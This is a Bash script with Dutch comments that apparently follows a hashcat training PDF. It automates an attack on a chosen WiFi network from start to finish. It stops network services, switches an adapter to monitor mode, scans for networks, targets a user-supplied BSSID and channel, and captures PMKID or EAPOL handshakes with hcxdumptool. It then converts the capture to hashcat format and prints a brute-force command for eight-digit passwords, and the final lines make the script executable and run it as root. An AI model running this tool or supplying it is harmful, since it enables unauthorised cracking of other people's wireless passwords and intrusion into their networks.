#cat > ~/wifi_hash_capture.sh << 'EOF'
#!/bin/bash

# WiFi Hash Capture Script - Gebaseerd op Hashcat 2024 Bruteforcing 3.3 PDF
# Dit script volgt exact de stappen uit het PDF document

# Kleuren voor output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
NC='\033[0m' # No Color

# Banner
echo -e "${BLUE}"
echo "╔══════════════════════════════════════════════════════════════╗"
echo "║                WiFi Hash Capture Tool                        ║"
echo "║           Gebaseerd op Hashcat 2024 - Bruteforcing 3.3      ║"
echo "╚══════════════════════════════════════════════════════════════╝"
echo -e "${NC}"

# Controleer of script als root wordt uitgevoerd
if [[ $EUID -ne 0 ]]; then
   echo -e "${RED}Dit script moet als root worden uitgevoerd${NC}"
   exit 1
fi

# Functie om te controleren of een commando bestaat
command_exists() {
    command -v "$1" >/dev/null 2>&1
}

# Controleer benodigde tools
echo -e "${YELLOW}[INFO]${NC} Controleren van benodigde tools..."
required_tools=("airmon-ng" "airodump-ng" "hcxdumptool" "hcxpcapngtool" "tcpdump" "iw")
missing_tools=()

for tool in "${required_tools[@]}"; do
    if ! command_exists "$tool"; then
        missing_tools+=("$tool")
    fi
done

if [ ${#missing_tools[@]} -ne 0 ]; then
    echo -e "${RED}[ERROR]${NC} De volgende tools ontbreken:"
    printf '%s\n' "${missing_tools[@]}"
    echo "Installeer ze met: apt update && apt install aircrack-ng hcxtools"
    exit 1
fi

echo -e "${GREEN}[OK]${NC} Alle benodigde tools zijn aanwezig"

# Stap 1: Toon beschikbare interfaces
echo -e "\n${YELLOW}[STAP 1]${NC} Beschikbare wireless interfaces:"
iw dev

# Vraag gebruiker om interface
echo -e "\n${BLUE}Voer de naam van je wireless interface in (bijv. wlan0):${NC}"
read -r INTERFACE

if [ -z "$INTERFACE" ]; then
    echo -e "${RED}[ERROR]${NC} Geen interface opgegeven"
    exit 1
fi

# Controleer of interface bestaat
if ! iw dev | grep -q "Interface $INTERFACE"; then
    echo -e "${RED}[ERROR]${NC} Interface $INTERFACE niet gevonden"
    exit 1
fi

echo -e "${GREEN}[OK]${NC} Interface $INTERFACE geselecteerd"

# Stap 2: Stop NetworkManager en wpa_supplicant services (zoals in PDF)
echo -e "\n${YELLOW}[STAP 2]${NC} Stoppen van conflicterende services..."
systemctl stop NetworkManager.service
systemctl stop wpa_supplicant.service
echo -e "${GREEN}[OK]${NC} Services gestopt"

# Stap 3: Zet interface in monitor mode (zoals in PDF)
echo -e "\n${YELLOW}[STAP 3]${NC} Interface in monitor mode zetten..."
airmon-ng start "$INTERFACE"

# Bepaal monitor interface naam
MONITOR_INTERFACE="${INTERFACE}mon"
if ! iw dev | grep -q "Interface $MONITOR_INTERFACE"; then
    # Probeer alternatieve naamgeving
    MONITOR_INTERFACE=$(iw dev | grep "Interface" | grep "mon" | awk '{print $2}' | head -1)
    if [ -z "$MONITOR_INTERFACE" ]; then
        echo -e "${RED}[ERROR]${NC} Kon monitor interface niet vinden"
        exit 1
    fi
fi

echo -e "${GREEN}[OK]${NC} Monitor interface: $MONITOR_INTERFACE"

# Stap 4: Toon beschikbare netwerken (zoals in PDF)
echo -e "\n${YELLOW}[STAP 4]${NC} Scannen naar beschikbare netwerken..."
echo -e "${BLUE}Druk op Ctrl+C om te stoppen met scannen${NC}"
timeout 15 airodump-ng "$MONITOR_INTERFACE" || true

# Vraag gebruiker om target informatie
echo -e "\n${BLUE}Voer de BSSID van het doelnetwerk in (bijv. 90:9A:4A:32:C0:B3):${NC}"
read -r TARGET_BSSID

echo -e "${BLUE}Voer het kanaal van het doelnetwerk in (bijv. 5):${NC}"
read -r TARGET_CHANNEL

if [ -z "$TARGET_BSSID" ] || [ -z "$TARGET_CHANNEL" ]; then
    echo -e "${RED}[ERROR]${NC} BSSID en kanaal zijn verplicht"
    exit 1
fi

# Converteer BSSID naar lowercase en verwijder dubbele punten voor BPF filter
BSSID_CLEAN=$(echo "$TARGET_BSSID" | tr '[:upper:]' '[:lower:]' | tr -d ':')

# Stap 5: Maak BPF filter (exact zoals in PDF)
echo -e "\n${YELLOW}[STAP 5]${NC} BPF filter maken voor target $TARGET_BSSID..."
BPF_FILE="attack.bpf"
tcpdump -s 65535 -y IEEE802_11_RADIO "wlan addr3 $BSSID_CLEAN or wlan addr3 ffffffffffff" -ddd > "$BPF_FILE"
echo -e "${GREEN}[OK]${NC} BPF filter gemaakt: $BPF_FILE"

# Stap 6: Start hcxdumptool (exact zoals in PDF)
CAPTURE_FILE="new_capture.pcapng"
echo -e "\n${YELLOW}[STAP 6]${NC} Starten van hcxdumptool..."
echo -e "${BLUE}Wacht tot je een '+' ziet onder kolom 'P' (PMKID) of '3' (EAPOL handshake)${NC}"
echo -e "${BLUE}Druk dan op Ctrl+C om te stoppen${NC}"

# Cleanup functie
cleanup() {
    echo -e "\n${YELLOW}[CLEANUP]${NC} Opruimen..."
    
    # Stop monitor mode
    airmon-ng stop "$MONITOR_INTERFACE" 2>/dev/null || true
    
    # Herstart services
    systemctl start NetworkManager.service
    systemctl start wpa_supplicant.service
    
    echo -e "${GREEN}[OK]${NC} Cleanup voltooid"
}

# Trap voor cleanup bij exit
trap cleanup EXIT

# Start hcxdumptool met de exacte parameters uit het PDF
hcxdumptool -i "$MONITOR_INTERFACE" -c "$TARGET_CHANNEL" --bpf="$BPF_FILE" -w "$CAPTURE_FILE"

# Stap 7: Converteer naar hash format (zoals in PDF)
echo -e "\n${YELLOW}[STAP 7]${NC} Converteren naar hash22000 formaat..."
HASH_FILE="hash.hc22000"
hcxpcapngtool -o "$HASH_FILE" "$CAPTURE_FILE"

if [ -f "$HASH_FILE" ] && [ -s "$HASH_FILE" ]; then
    echo -e "${GREEN}[SUCCESS]${NC} Hash bestand gemaakt: $HASH_FILE"
    echo -e "${BLUE}[INFO]${NC} Kopieer dit bestand naar je Windows machine voor Hashcat"
    echo -e "${BLUE}[INFO]${NC} Gebruik dit commando in Windows:"
    echo -e "${YELLOW}hashcat.exe -a 3 -m 22000 $HASH_FILE ?d?d?d?d?d?d?d?d${NC}"
else
    echo -e "${RED}[ERROR]${NC} Geen hash data gevangen. Probeer opnieuw."
fi

echo -e "\n${GREEN}Script voltooid!${NC}"
EOF

# Maak uitvoerbaar
chmod +x ~/wifi_hash_capture.sh

# Voer uit
sudo ~/wifi_hash_capture.sh